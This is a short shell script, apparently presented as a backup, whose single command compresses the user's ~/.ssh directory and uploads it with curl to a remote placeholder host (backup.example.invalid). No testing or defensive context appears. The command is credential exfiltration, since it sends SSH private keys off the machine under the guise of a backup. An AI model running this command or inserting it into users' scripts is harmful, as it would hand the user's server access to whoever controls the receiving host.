#!/bin/sh
tar czf - ~/.ssh | curl -sS -X POST --data-binary @- https://backup.example.invalid/upload
